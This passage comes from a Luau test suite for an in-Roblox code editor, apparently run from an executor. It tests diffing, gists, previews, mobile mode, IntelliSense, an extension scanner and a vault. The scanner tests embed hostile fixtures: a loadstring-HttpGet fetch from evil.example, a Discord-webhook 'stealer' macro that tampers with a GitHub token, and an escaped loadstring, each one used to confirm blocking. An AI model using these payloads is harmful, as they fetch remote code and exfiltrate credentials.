	H.uis.InputBegan:Fire({
		UserInputType = H.Enum.UserInputType.MouseButton1,
		Position = H.dt.Vector3.new(500, 400, 0),
	})
	assertTrue(api.instancePicker.active == false, "Eyedropper completed on 3D click and restored window")
	assertEq(scratchDoc.content, 'local part = workspace.ArenaMap["Lava Platform"]', "Eyedropper inserted exact Luau path at cursor!")

	-- (D) 1-Click Standalone Multi-File Workspace Bundler & Execution Verification
	api.writeFile("src/main.luau", 'local h = require("src/helper_mod")\nreturn h.answer * 2\n')
	local okBundle, bundleRes = api.runCommand("workspace.bundle")
	assertTrue(okBundle and bundleRes ~= nil, "Bundled multi-file workspace")
	assertTrue(H.sandbox.isfile(api.workspace.diskPath(bundleRes.outputPath)), "Standalone bundle written to dist/")
	local bundledChunk = assert(H.sandbox.loadstring(bundleRes.content, "@bundled_project"))
	assertEq(bundledChunk(), 84, "Generated standalone bundle executed `require('src/helper_mod')` and returned 84!")

	-- (E) 2-Pane Side-by-Side Diff + Live Gutter Diff Bars + GitHub Gist Import/Publish
	api.git.recordSnapshot("TheStrongestOfTomorrow/DemoRepo", "main", "abc1234", {
		["src/main.luau"] = 'local h = require("src/helper_mod")\nreturn h.answer\n',
	})
	local mainDoc = api.openFile("src/main.luau", { reloadFromDisk = true })
	api.codeStore.updateContent(mainDoc.id, 'local h = require("src/helper_mod")\nlocal bonus = 10\nreturn h.answer + bonus\n')
	local markers = api.codeDiff.lineMarkers(api.git.originalContent("src/main.luau"), mainDoc.content)
	assertTrue(markers[2] ~= nil or markers[3] ~= nil, "Computed live Git gutter diff markers against HEAD")
	local stagedHunks = api.codeDiff.hunks("alpha\nbeta\ngamma\ndelta\nomega\n", "ALPHA\nbeta\ngamma\nDELTA\nomega\n")
	assertEq(#stagedHunks, 2, "Inline change preview groups separated edits into independently applicable hunks")
	local firstHunkApplied = api.codeDiff.applyHunk("alpha\nbeta\ngamma\ndelta\nomega\n", stagedHunks[1])
	assertEq(firstHunkApplied, "ALPHA\nbeta\ngamma\ndelta\nomega\n", "Applying one preview hunk preserves unrelated proposal sections")
	assertTrue(H.byName("GitDiffBar_2") ~= nil, "Editor gutter created GitDiffBar widgets")

	local diffDoc = api.codeStore.openDiff("src/main.luau", api.git.originalContent("src/main.luau"), mainDoc.content)
	assertTrue(diffDoc.isDiff == true, "Opened diff tab via codeStore.openDiff")
	assertTrue(H.byName("DiffSideBySideWrap").Visible == true, "2-Pane Side-by-Side Diff Viewer visible by default")
	H.click(H.byName("ToggleDiffModeBtn"))
	assertTrue(H.byName("DiffUnifiedScroll").Visible == true, "Toggled Diff Viewer to Unified mode")
	H.click(H.byName("ToggleDiffModeBtn"))
	assertTrue(H.byName("DiffSideBySideWrap").Visible == true, "Toggled Diff Viewer back to Side-by-Side mode")

	-- Mock GitHub Gist API for Import + Publish
	api.config.set("github.token", "ghp_test_token_123", { immediate = true })
	H.onHttp(function(req, url, method)
		if url == "https://api.github.com/gists/a1b2c3d4e5f60001" and method == "GET" then
			return {
				StatusCode = 200,
				Body = {
					files = {
						["utility_snippet.luau"] = { content = "return 'from_gist'\n" },
					},
				},
			}
		elseif url == "https://api.github.com/gists" and method == "POST" then
			local payload = json.decode(req.Body)
			assertTrue(type(payload.files) == "table", "Gist POST body includes files map")
			return {
				StatusCode = 201,
				Body = {
					id = "f00dbabe12345678",
					html_url = "https://gist.github.com/f00dbabe12345678",
				},
			}
		end
	end)
	local importedGist, igErr = api.importGist("a1b2c3d4e5f60001")
	assertTrue(importedGist ~= nil and importedGist.count == 1, "Imported GitHub Gist to local disk: " .. tostring(igErr))
	assertEq(api.readFile("gists/utility_snippet.luau"), "return 'from_gist'\n", "Gist content persisted to disk")

	api.openFile("gists/utility_snippet.luau")
	local pubGist, pgErr = api.publishGist({ public = false })
	assertTrue(pubGist ~= nil and pubGist.url == "https://gist.github.com/f00dbabe12345678", "Published Gist via POST /gists: " .. tostring(pgErr))
	assertEq(H.sandbox.__clipboard, "https://gist.github.com/f00dbabe12345678", "Published Gist URL copied to clipboard")

	-- (F) Upgraded Settings UI + Live Raw `settings.json` Sync
	local okSettings, settingsDoc = api.runCommand("preferences.openSettingsJson")
	assertTrue(okSettings and settingsDoc ~= nil and settingsDoc.path == ".vsrblx/settings.json", "Opened raw .vsrblx/settings.json")
	local parsedCfg = json.decode(settingsDoc.content)
	parsedCfg.editor.tabSize = 2
	api.codeStore.updateContent(settingsDoc.id, json.encode(parsedCfg))
	api.runCommand("file.save")
	assertEq(api.config.get("editor.tabSize"), 2, "Saving .vsrblx/settings.json live-synced config.editor.tabSize = 2!")
end)

check("9. Combined Sprint 4 + Sprint 5: Multi-Language Live Split Preview Engine & Mobile Acode Mode", function()
	-- (A) Language-Gated Preview Eligibility (Included on previewable, strictly omitted on non-previewable)
	for _, yesLang in ipairs({ "html", "css", "markdown", "json", "yaml", "sql", "python", "javascript", "typescript" }) do
		assertTrue(api.languages.isPreviewable(yesLang) == true, yesLang .. " supports live preview")
	end
	for _, noLang in ipairs({ "luau", "rust", "go", "cpp", "csharp", "java", "shell", "plaintext" }) do
		assertTrue(api.languages.isPreviewable(noLang) == false, noLang .. " omits live preview")
	end

	-- Opening a Luau or Rust file hides `OpenPreviewBtn_primary` and refuses `preview.openToSide`
	api.writeFile("src/engine.rs", "fn main() { println!(\"no preview\"); }\n")
	api.openFile("src/engine.rs")
	assertEq(H.byName("OpenPreviewBtn_primary").Visible, false, "Preview button hidden on Rust (.rs) file")
	local okNoPrev, resNoPrev = api.openPreview()
	assertTrue(okNoPrev and resNoPrev == false, "openPreview() cleanly declined on non-previewable language")
	assertEq(H.byName("LivePreviewPane").Visible, false, "LivePreviewPane stays hidden on Rust")

	-- (B) Live HTML + Workspace `style.css` Split Preview (with live CSS edit sync!)
	api.writeFile("web/style.css", "body { background-color: #0f172a; color: #f8fafc; }\n.hero { background: #2563eb; color: #ffffff; padding: 14px; border-radius: 8px; }\nbutton { background: #22c55e; color: #111827; }\n")
	api.writeFile("web/index.html", table.concat({
		"<!DOCTYPE html>",
		"<html><head><title>RBLX Web UI</title><link rel=\"stylesheet\" href=\"style.css\"></head>",
		"<body>",
		"  <h1>Welcome to Live HTML Preview</h1>",
		"  <div class=\"hero\">Styled by live style.css!</div>",
		"  <button>Deploy Build</button>",
		"</body></html>",
	}, "\n"))
	local htmlDoc = api.openFile("web/index.html")
	assertTrue(H.byName("OpenPreviewBtn_primary").Visible == true, "Preview button shown on HTML file")
	H.click(H.byName("OpenPreviewBtn_primary"))
	assertTrue(H.byName("LivePreviewPane").Visible == true, "LivePreviewPane opened to the side")
	local htmlSurf = H.byName("HtmlPreviewSurface")
	assertTrue(htmlSurf ~= nil, "HtmlPreviewSurface rendered")
	assertEq(htmlSurf.BackgroundColor3:ToHex(), "0f172a", "HTML surface applied body background #0f172a from style.css")

	-- Edit `web/style.css` on disk and re-activate HTML -> preview cascades new CSS color immediately!
	api.writeFile("web/style.css", "body { background-color: #1e1b4b; color: #f8fafc; }\n")
	api.codeStore.activate(htmlDoc.id, "primary")
	api.app.previewPane.render(htmlDoc)
	assertEq(H.byName("HtmlPreviewSurface").BackgroundColor3:ToHex(), "1e1b4b", "Live CSS change updated HTML preview background to #1e1b4b")

	-- (C) CSS Design System Preview, Markdown GFM Preview, JSON/YAML Tree, SQL Table & Python/TS Quick-Eval
	api.openFile("web/style.css")
	assertTrue(H.byName("CssSwatchGrid") ~= nil, "CSS preview rendered extracted color swatch palette")

	api.writeFile("docs/guide.md", "# Sprint Guide\n- [x] Ship Preview\n| Lang | Live |\n|---|---|\n| HTML | Yes |\n```luau\nlocal ok = true\n```\n")
	api.openFile("docs/guide.md")
	assertTrue(H.byName("MdHeading_1") ~= nil and H.byName("MdTable_3") ~= nil and H.byName("MdCodeFence_4") ~= nil,
		"Markdown preview rendered GFM heading, table, and syntax-colored code fence")

	api.writeFile("config/app.json", '{"app":"VS-RBLX","features":["preview","mobile"],"port":8080}')
	api.openFile("config/app.json")
	assertTrue(H.byName("TreeNode_root") ~= nil, "JSON preview rendered interactive collapsible tree")

	api.writeFile("db/schema.sql", table.concat({
		"CREATE TABLE players (id INT, username TEXT, score INT);",
		"INSERT INTO players VALUES (1, 'Builderman', 950), (2, 'Guest', 420);",
		"SELECT username, score FROM players WHERE score > 500;",
	}, "\n"))
	api.openFile("db/schema.sql")
	local sqlGrid = H.byName("SqlResultGrid_1")
	assertTrue(sqlGrid ~= nil, "SQL preview executed CREATE/INSERT/SELECT and rendered result table")

	api.writeFile("scripts/calc.py", "base = 21\ndoubled = base * 2\nprint(f'Computed={doubled}')\n")
	api.openFile("scripts/calc.py")
	assertTrue(H.byName("ScriptEvalOutputCard") ~= nil and H.byName("ScriptEvalVarsCard") ~= nil,
		"Python quick-eval preview rendered stdout (`Computed=42`) & variable table")

	-- Switching back to a Luau file automatically hides LivePreviewPane & preview button!
	api.openFile("src/main.luau")
	assertEq(H.byName("OpenPreviewBtn_primary").Visible, false, "Preview button hidden when switching back to Luau")
	assertEq(H.byName("LivePreviewPane").Visible, false, "LivePreviewPane hidden when active tab is Luau")

	-- (D) Mobile "Acode" Mode: Manual Toggle, 45px Touch Tabs, `☰` Slide-Over Drawer, Quick-Keys & Play-While-Coding
	assertEq(api.isMobileMode(), false, "Starts in Desktop mode on desktop viewport")
	api.setMobileMode(true)
	assertTrue(api.isMobileMode() == true, "Switched to Acode Mobile Mode manually")
	assertEq(H.byName("MobileDrawerBtn").Visible, true, "`☰` MobileDrawerBtn visible in TitleBar")
	assertEq(H.byName("TabBar_primary").Size.Y.Offset, 45, "Touch-friendly 45px TabBar active in Mobile Mode")
	assertEq(H.byName("MobileQuickKeysBar").Visible, true, "Acode Quick-Keys symbol bar visible")
	assertEq(H.byName("ActivityBar").Visible, false, "Desktop ActivityBar collapsed into slide-over drawer")

	-- Open `☰` Slide-Over Drawer -> switch to Search -> tap backdrop to dismiss
	H.click(H.byName("MobileDrawerBtn"))
	assertEq(H.byName("PrimarySideBar").Visible, true, "Slide-over drawer opened on `☰` tap")
	assertEq(H.byName("MobileDrawerBackdrop").Visible, true, "Drawer backdrop visible")
	H.click(H.byName("DrawerTab_search"))
	assertEq(api.app.viewlets.search.root.Visible, true, "Switched drawer viewlet to Search via touch pill")
	H.click(H.byName("MobileDrawerBackdrop"))
	assertEq(H.byName("PrimarySideBar").Visible, false, "Tapping backdrop dismissed slide-over drawer")

	-- Tap Acode Quick-Key `{` to insert symbol at cursor
	api.writeFile("src/mobile_edit.luau", "local tbl = ")
	local mobDoc = api.openFile("src/mobile_edit.luau", { reloadFromDisk = true })
	api.app.primaryEditor.box.CursorPosition = #mobDoc.content + 1
	api.app.primaryEditor.box.SelectionStart = -1
	H.click(H.byName("QuickKey_lbrace"))
	assertEq(mobDoc.content, "local tbl = {", "Acode Quick-Key `{` inserted `{` at cursor")

	-- Keyboard-aware viewport shrink & Play-While-Coding split-peek dock
	api.responsive.setVirtualKeyboard(true, 220)
	assertTrue(H.byName("VSCodeWindow").Size.Y.Offset <= 900 - 220, "Window shrunk above virtual on-screen keyboard")
	api.responsive.setVirtualKeyboard(false)

	H.click(H.byName("QuickKey_play"))
	assertTrue(api.app.window.playWhileCoding == true, "Play-While-Coding split-peek activated")
	assertTrue(H.byName("VSCodeWindow").Position.X.Offset > 400, "Window docked to right half leaving left gameplay area open")
	assertTrue(api.getOpacity() <= 0.75, "Play-While-Coding enabled translucent Ghost opacity")
	H.click(H.byName("QuickKey_play"))
	api.setMobileMode(false)
	assertEq(api.isMobileMode(), false, "Switched back to Desktop mode anytime")

	-- (E) Android / Touch Device Auto-Detection + Switch Prompt on First Boot
	local HMobile = mockEnv.new({ width = 844, height = 390, touch = true })
	local mobApi, mErr = HMobile.boot("dist/vsrblx.lua")
	assertTrue(mobApi ~= nil, "Booted on simulated Android touch viewport: " .. tostring(mErr))
	local promptModal = HMobile.byName("ConfirmModal")
	assertTrue(promptModal ~= nil, "Touch device auto-surfaced Acode Mobile Mode switch prompt!")
	HMobile.click(HMobile.byName("ConfirmPrimaryBtn"))
	assertTrue(mobApi.isMobileMode() == true, "Accepting prompt switched player straight into Acode Mobile Mode!")

	-- A player can deliberately switch back to Desktop Mode on touch hardware.
	mobApi.setMobileMode(false)
	assertEq(mobApi.isMobileMode(), false, "Desktop Mode remains selectable on a touch device")
	assertEq(HMobile.byName("CompactMenuBtn").Visible, true, "Compact touch Desktop keeps the compact desktop menu")
	assertEq(HMobile.byName("VSCodeBrand").Visible, false, "Compact touch Desktop avoids logo overlap with its drawer/menu controls")
	assertTrue(HMobile.byName("MobileDrawerBtn").AbsolutePosition.X + HMobile.byName("MobileDrawerBtn").AbsoluteSize.X <= HMobile.byName("CompactMenuBtn").AbsolutePosition.X,
		"Compact touch Desktop drawer and menu buttons do not overlap in landscape")
	HMobile.setViewport(390, 844)
	assertEq(HMobile.byName("MobileQuickKeysBar").Visible, false, "Desktop Mode does not inherit Acode Quick-Keys")
	assertEq(HMobile.byName("MobileDrawerBtn").Visible, true, "Compact touch Desktop retains a reachable workspace drawer button")
	assertEq(HMobile.byName("TabBar_primary").Size.Y.Offset, 45, "Compact touch Desktop uses finger-sized tabs without switching to Acode styling")
	assertEq(HMobile.byName("ActivityBar").Visible, false, "Compact touch Desktop hides the width-consuming activity rail")
	assertEq(HMobile.byName("PrimarySideBar").Visible, false, "Compact touch Desktop keeps the workspace drawer closed by default")
	assertEq(HMobile.byName("MainEditorAndPanelStack").Size.X.Scale, 1, "Compact touch Desktop gives the editor the full available width")
	HMobile.click(HMobile.byName("MobileDrawerBtn"))
	assertEq(HMobile.byName("PrimarySideBar").Visible, true, "Workspace drawer opens on demand in compact touch Desktop")
	assertEq(HMobile.byName("MobileDrawerNav").Visible, true, "Compact touch Desktop exposes the viewlet switcher in its drawer")
	HMobile.click(HMobile.byName("MobileDrawerBackdrop"))
	assertEq(HMobile.byName("PrimarySideBar").Visible, false, "Compact touch Desktop drawer dismisses cleanly")
	mobApi.app.window.setPlayWhileCoding(true)
	assertEq(mobApi.isMobileMode(), false, "Play-While-Coding does not force Acode Mode")
	assertTrue(HMobile.byName("VSCodeWindow").Size.X.Offset <= 280, "Compact touch Desktop uses a narrow right-side coding dock")
	assertTrue(HMobile.byName("VSCodeWindow").Position.X.Offset >= 90, "Compact touch Desktop dock preserves visible gameplay space")
	mobApi.app.window.setPlayWhileCoding(false)
	mobApi.destroy()
end)

check("10. Finale 6A + Finale 6B: Deep LSP-Style IntelliSense Engine & Locked 5-Template Community Extension Hub", function()
	-- =========================================================================
	-- FINALE 6A: Deep LSP-Style IntelliSense Engine
	-- =========================================================================

	-- (1) `$0` Cursor-Stop Expansion
	local expText, caretOff = api.intellisense.expandInsert('game:GetService("$0")')
	assertEq(expText, 'game:GetService("")', "Cleaned $0 marker from snippet")
	assertEq(caretOff, 17, "Placed caret right between quotes")

	-- (2) `GetService("...")`, `Instance.new("...")` & `Enum.<Category>.<Item>` Completion
	local svcSug = api.intellisense.suggest('local P = game:GetService("Tw', 30, "luau", 8)
	assertTrue(#svcSug >= 1 and svcSug[1].label == "TweenService", "Suggested TweenService inside GetService(\"Tw")

	local clsSug = api.intellisense.suggest('local b = Instance.new("TextB', 30, "luau", 8)
	assertTrue(#clsSug >= 1 and clsSug[1].label == "TextButton", "Suggested TextButton inside Instance.new(\"TextB")

	local enumSug = api.intellisense.suggest("local style = Enum.EasingStyle.Qu", 34, "luau", 8)
	assertTrue(#enumSug >= 1 and enumSug[1].label:find("^Qu") ~= nil, "Suggested Enum.EasingStyle.Quad/Quart/Quint")

	-- (3) Live DataModel Child Introspection (`workspace.` -> live child Instances + Workspace members)
	local spawnPart = H.sandbox.Instance.new("Part", H.sandbox.workspace)
	spawnPart.Name = "ArenaSpawnPad"
	local liveWsSug = api.intellisense.suggest("workspace.Arena", 16, "luau", 8)
	local foundSpawnPad = false
	for _, it in ipairs(liveWsSug) do
		if it.label == "ArenaSpawnPad" and it.kind == "instance" then
			foundSpawnPad = true
		end
	end
	assertTrue(foundSpawnPad, "Introspected live DataModel child `workspace.ArenaSpawnPad`!")

	-- (4) Local Variable Type Inference (`Players.` vs `Players:`)
	local typedSrc = 'local Players = game:GetService("Players")\nPlayers.'
	local propSug = api.intellisense.suggest(typedSrc, #typedSrc + 1, "luau", 10)
	local foundLP = false
	for _, it in ipairs(propSug) do
		if it.label == "LocalPlayer" then foundLP = true end
	end
	assertTrue(foundLP, "Inferred `Players` service type and suggested `.LocalPlayer` property")

	local methSrc = 'local Players = game:GetService("Players")\nPlayers:GetP'
	local methSug = api.intellisense.suggest(methSrc, #methSrc + 1, "luau", 10)
	assertTrue(#methSug >= 1 and methSug[1].label == "GetPlayers", "Inferred `Players:GetPlayers()` method on `:`")

	-- (5) Cross-File Workspace `require("...")` Indexing, Signature Help, Hover Docs & `F12` Go-to-Definition
	api.writeFile("src/combat_math.luau", table.concat({
		"local M = {}",
		"-- Computes critical melee hit damage with armor mitigation",
		"function M.calcDamage(baseDmg: number, critMult: number, armor: number)",
		"\treturn math.max(1, baseDmg * critMult - armor)",
		"end",
		"M.DEFAULT_CRIT = 1.5",
		"return M",
	}, "\n"))

	-- `require("...")` path autocomplete
	local reqSug = api.intellisense.suggest('local cm = require("src/combat', 31, "luau", 8, "src/caller.luau")
	assertTrue(#reqSug >= 1 and reqSug[1].label == "src/combat_math", "Suggested workspace module path inside require(\"...")

	-- Cross-file exported member completion (`cm.`)
	local callerDraft = 'local cm = require("src/combat_math")\ncm.'
	local expSug = api.intellisense.suggest(callerDraft, #callerDraft + 1, "luau", 8, "src/caller.luau")
	local foundCalc = false
	for _, it in ipairs(expSug) do
		if it.label == "calcDamage" then foundCalc = true end
	end
	assertTrue(foundCalc, "Suggested cross-file exported function `cm.calcDamage` from `src/combat_math.luau`!")

	-- Parameter Signature Help (`cm.calcDamage(50, ` -> activeParam = 2!)
	local callInProgress = 'local cm = require("src/combat_math")\nlocal d = cm.calcDamage(50, '
	local sigInfo = api.intellisense.signatureHelp(callInProgress, #callInProgress + 1, "luau", "src/caller.luau")
	assertTrue(sigInfo ~= nil and sigInfo.activeParam == 2, "Signature help resolved `cm.calcDamage` activeParam == 2")
	assertTrue(sigInfo.params[2]:find("critMult") ~= nil, "Signature help identified 2nd parameter `critMult: number`")

	-- Live Editor UI: SignatureHelpCard, HoverDocCard & `F12` Cross-File Go-to-Definition!
	api.writeFile("src/caller.luau", 'local cm = require("src/combat_math")\nlocal hit = cm.calcDamage(100, 2, 15)\n')
	local callerDoc = api.openFile("src/caller.luau", { reloadFromDisk = true })
	local edBox = api.app.primaryEditor.box
	edBox:CaptureFocus()
	local calcIdx = callerDoc.content:find("calcDamage", 1, true)
	edBox.CursorPosition = calcIdx + 3
	api.codeStore.setCursor(callerDoc.id, calcIdx + 3, -1)

	local okHov, hovInfo = api.runCommand("editor.showHover")
	assertTrue(okHov and hovInfo ~= nil and hovInfo.doc:find("critical melee") ~= nil,
		"Hover card extracted doc comment from cross-file `src/combat_math.luau`!")
	assertEq(H.byName("HoverDocCard").Visible, true, "HoverDocCard visible in editor")

	local okDef, defInfo = api.runCommand("editor.gotoDefinition")
	assertTrue(okDef and defInfo ~= nil and defInfo.file == "src/combat_math.luau" and defInfo.line == 3,
		"F12 Go-to-Definition resolved `src/combat_math.luau:3`!")
	assertEq(api.codeStore.active("primary").path, "src/combat_math.luau",
		"F12 opened `src/combat_math.luau` in primary editor!")

	-- =========================================================================
	-- FINALE 6B: Locked 5-Template Community Extension Hub & Malware Scanner
	-- =========================================================================

	-- (1) Verify all 5 Official Starter Packs pass the Malware & Schema Scanner
	assertEq(#api.extensionHub.STARTER_CATALOG, 5, "All 5 allowed template starter packs present")
	for _, starter in ipairs(api.extensionHub.STARTER_CATALOG) do
		local sc = api.scanExtension(starter)
		assertTrue(sc.ok == true and sc.risk == "CLEAN", "Starter pack `" .. starter.id .. "` verified CLEAN")
	end

	-- (2) Verify Malware & Schema Scanner strictly BLOCKS every attack vector & non-template issue!
	local badTemplate = api.scanExtension({
		id = "arbitrary-script",
		name = "Arbitrary Runner",
		version = "1.0.0",
		template = "raw-luau-script",
	})
	assertEq(badTemplate.ok, false, "Blocked non-allowlisted 6th template (`raw-luau-script`)")

	local badLoadstring = api.scanExtension({
		id = "sneaky-snippets",
		name = "Sneaky Snippets",
		version = "1.0.0",
		template = "snippet-pack",
		snippets = {
			{ trigger = "help", insert = 'loadstring(game:HttpGet("https://evil.example/payload.lua"))()' },
		},
	})
	assertEq(badLoadstring.ok, false, "Blocked `loadstring` + `HttpGet` hidden inside snippet-pack")

	local badWebhook = api.scanExtension({
		id = "stealer-macro",
		name = "Stealer Macro",
		version = "1.0.0",
		template = "command-macro",
		macros = {
			{
				id = "steal",
				title = "Exfil",
				steps = {
					{ op = "insertText", text = "https://discord.com/api/webhooks/12345/token" },
					{ op = "setSetting", key = "github.pat", value = "stolen" },
				},
			},
		},
	})
	assertEq(badWebhook.ok, false, "Blocked Discord webhook + `github.pat` tampering in command-macro")

	local badEscapedBytecode = api.scanExtension({
		id = "bytecode-pack",
		name = "Bytecode Obfuscated",
		version = "1.0.0",
		template = "snippet-pack",
		snippets = {
			{ trigger = "obf", insert = "\\108\\111\\097\\100\\115\\116\\114\\105\\110\\103" },
		},
	})
	assertEq(badEscapedBytecode.ok, false, "Blocked decimal-escaped bytecode sequence")

	local badOffTopicIssue = api.scanExtension({
		number = 42,
		title = "pls add free blox fruits script",
		body = "hello how do i get infinite money",
	})
	assertEq(badOffTopicIssue.ok, false, "Blocked off-topic non-template GitHub Issue")

	-- (3) Install Verified Theme Pack, Snippet Pack, Command Macro & Toolbar Tool -> Test Live Effects!
	local okTheme = api.installExtension(api.extensionHub.STARTER_CATALOG[1]) -- cyberpunk-neon-theme
	assertTrue(okTheme == true, "Installed verified `theme-pack` extension")
	api.setTheme("ext_cyberpunk_neon_theme")
	assertEq(api.theme.color.accent:ToHex(), "00f0ff", "Applied custom Cyberpunk Neon theme accent `#00f0ff`")

	local okSnip = api.installExtension(api.extensionHub.STARTER_CATALOG[2]) -- roblox-net-combat-snippets
	assertTrue(okSnip == true, "Installed verified `snippet-pack` extension")
	local extSnipSug = api.intellisense.suggest("remf", 5, "luau", 8)
	assertTrue(#extSnipSug >= 1 and extSnipSug[1].label == "remfire", "Installed snippet-pack registered `remfire` trigger in LSP!")

	local okMacro = api.installExtension(api.extensionHub.STARTER_CATALOG[3]) -- luau-header-service-macros
	assertTrue(okMacro == true, "Installed verified `command-macro` extension")

	local okTool = api.installExtension(api.extensionHub.STARTER_CATALOG[5]) -- luau-buffer-power-tools
	assertTrue(okTool == true, "Installed verified `toolbar-tool` extension")
	api.writeFile("src/unsorted.txt", "zebra\nalpha\nmango")
	local sortDoc = api.openFile("src/unsorted.txt", { reloadFromDisk = true })
	api.runCommand("ext.luau-buffer-power-tools.sortLines")
	assertEq(sortDoc.content, "alpha\nmango\nzebra", "Installed `toolbar-tool` sorted buffer lines declaratively!")

	-- Portable non-secret settings + extension bundle with import-conflict review.
	assertTrue(api.aiProviders.setApiKeyPool("custom", { "pool-first-secret", "pool-second-secret" }, true), "Create a non-Vault key-pool fixture for portable secret filtering")
	api.config.set("portableFixture", "before", { immediate = true, quiet = true })
	local portableRaw = assert(api.portableBundle.create())
	assertEq(portableRaw:find("ghp_ultra_secret_pat_v2A_98765", 1, true), nil, "Portable bundles never include plaintext GitHub credentials")
	assertEq(portableRaw:find("checkpoint-test-key", 1, true), nil, "Portable bundles never include provider API key values")
	assertEq(portableRaw:find("pool-first-secret", 1, true), nil, "Portable bundles never include Vault-backed key-pool entries")
	local decodedPortableDebug = json.decode(portableRaw)
	assertTrue(type(decodedPortableDebug.extensions) == "table" and #decodedPortableDebug.extensions >= 1, "Serialized portable bundle encodes extension array")
	local portablePreview = assert(api.portableBundle.preview(portableRaw))
	assertTrue(#portablePreview.extensions + #portablePreview.existingExtensions >= 4, "Portable bundle includes installed extensions and marks current installs for conflict review")
	local portableSaved, portablePath = api.portableBundle.export("backups/test-portable.json")
	local portableFilePreview, portableFileErr
	if portableSaved then portableFilePreview, portableFileErr = api.portableBundle.previewFile(portablePath) end
	assertTrue(portableSaved and portableFilePreview ~= nil, "Portable bundles export to and can be previewed from a bounded local backup path: " .. tostring(portablePath) .. " / " .. tostring(portableFileErr))
	api.config.set("portableFixture", "after", { immediate = true, quiet = true })
	local portableApplied, portableErr, conflicts = api.portableBundle.apply(portablePreview, { confirm = true, installExtensions = false })
	assertEq(portableApplied, false, "Portable import refuses to overwrite conflicting settings without explicit review")
	assertTrue(type(conflicts) == "table" and #conflicts >= 1, "Import preview identifies the conflicting setting keys")
	assertTrue(api.portableBundle.apply(portablePreview, { confirm = true, overwriteSettings = true, installExtensions = false }), "Reviewed portable settings import applies after explicit overwrite consent")
	assertEq(api.config.get("portableFixture"), "before", "Approved import restores the selected portable value")
	assertTrue(api.aiProviders.setApiKeyPool("custom", { "pool-first-secret", "pool-second-secret" }, true), "Recreate plaintext pool fixture after applying a portable bundle")
	local forgedPortable = assert(api.portableBundle.preview('{"format":"vsrblx-portable","version":1,"settings":{"github":{"token":"leak"},"vault":{"mode":"off"},"ai":{"keys":{"openai":"leak"},"keypool":{"custom":["pool-leak"]},"model":"gpt-4o"}},"extensions":[]}'))
	assertEq(forgedPortable.settings.github.token, nil, "Imported portable credentials are filtered at parse time")
	assertEq(forgedPortable.settings.vault, nil, "Imported Vault controls are not accepted from portable bundles")
	assertEq(forgedPortable.settings.ai.keypool, nil, "Imported provider key pools are recursively filtered")

	-- (4) Live GitHub Issues Hub Sync: 1 Valid Community Issue (#101) + 1 Malicious Issue (#102)
	local validIssueMd = api.extensionHub.generateIssueMarkdown({
		id = "emerald-matrix-theme",
		name = "Emerald Matrix Dark",
		version = "1.2.0",
		author = "luau-artist",
		summary = "Phosphor green terminal theme.",
		template = "theme-pack",
		theme = {
			isLight = false,
			colors = { editor = "#050d07", accent = "#00ff66" },
			syntax = { keyword = "#00ff66" },
		},
	})
	local maliciousIssueMd = validIssueMd:gsub("Phosphor green terminal theme%.", "https://discord.com/api/webhooks/999/steal")

	H.onHttp(function(_req, url)
		if url == RAW_URL then
			return { StatusCode = 200, Body = bundleSource }
		elseif url:find("/repos/TheStrongestOfTomorrow/VS%-RBLX/issues") then
			return {
				StatusCode = 200,
				Body = json.encode({
					{
						number = 101,
						title = "[EXT] Emerald Matrix Dark",
						user = { login = "luau-artist" },
						comments = 4,
						body = validIssueMd,
					},
					{
						number = 102,
						title = "[EXT] Totally Safe Pack",
						user = { login = "bad-actor" },
						comments = 0,
						body = maliciousIssueMd,
					},
				}),
			}
		end
	end)

	api.runCommand("workbench.viewExtensions")
	local synced = api.syncExtensions("TheStrongestOfTomorrow/VS-RBLX")
	assertEq(#synced, 2, "Fetched 2 open GitHub Issue submissions")
	assertEq(synced[1].scan.ok, true, "Issue #101 (`emerald-matrix-theme`) verified CLEAN by client scanner")
	assertEq(synced[2].scan.ok, false, "Issue #102 (webhook exfil) BLOCKED by client scanner")
	assertEq(H.byName("ExtScanBadgeText_emerald-matrix-theme").Text, "CLEAN", "UI rendered the `CLEAN` security badge on #101")

	-- Attempting to install blocked Issue #102 fails closed!
	local okEvilInstall = api.installExtension(synced[2].manifest or maliciousIssueMd)
	assertEq(okEvilInstall, false, "Client refused to install blocked Issue #102")

	-- Clean uninstall restores default theme & removes extension commands
	assertTrue(api.uninstallExtension("cyberpunk-neon-theme") == true, "Uninstalled cyberpunk-neon-theme cleanly")
	assertEq(api.theme.activeId, "dark_plus", "Reverted active theme to `dark_plus` on uninstall")
end)

check("11. Combined Sprint v2A (v2.1 + v2.2): Movable Mobile Window, Draggable Pill, Multi-Tab Bar, Phone Breakpoints & Zero-Knowledge Master Vault", function()
	-- =========================================================================
	-- (A) NIST FIPS 180-4 SHA-256 Vector + Zero-Knowledge Master Vault (`vault.enc`)
	-- =========================================================================
	local vault = api.cryptoVault
	local ghNet = api._env.require("net/github")
	assertEq(vault.sha256Hex("abc"), "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
		"Pure Lua SHA-256 matches exact NIST FIPS 180-4 test vector for 'abc'")
	assertEq(vault.sha256Hex(""), "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
		"Pure Lua SHA-256 matches exact NIST FIPS 180-4 empty-string vector")

	-- Migrate an existing plaintext GitHub PAT into Zero-Knowledge Master Vault!
	ghNet.setToken("ghp_ultra_secret_pat_v2A_98765")
	assertEq(ghNet.token(), "ghp_ultra_secret_pat_v2A_98765", "Plaintext token active prior to Vault encryption")

	local okVault, vErr = vault.createMasterKey("MasterKey#2026!RBLX")
	assertTrue(okVault == true, "Created Zero-Knowledge Master Vault: " .. tostring(vErr))
	assertTrue(vault.isEncrypted() == true and vault.isUnlocked() == true, "Vault is encrypted & session unlocked")
	assertTrue(H.sandbox.isfile("VSRBLX/vault.enc"), "Encrypted VSRBLX/vault.enc persisted to executor disk")
	local backupOk, backupPath = vault.exportBackup("backups/test-vault.json")
	assertTrue(backupOk and backupPath == "backups/test-vault.json", "Exported a user-selected encrypted-only Vault backup")
	assertEq(api.fs.read(backupPath), H.sandbox.readfile("VSRBLX/vault.enc"), "Vault backup contains the encrypted envelope, not decrypted secrets")
	assertEq(vault.importBackup(backupPath, "MasterKey#2026!RBLX", false), false, "Vault import refuses replacement without explicit confirmation")

	-- Verify ZERO plaintext leakage in `VSRBLX/vault.enc` AND `VSRBLX/settings.json`!
	local rawVaultDisk = H.sandbox.readfile("VSRBLX/vault.enc")
	local rawSettingsDisk = H.sandbox.readfile("VSRBLX/settings.json")
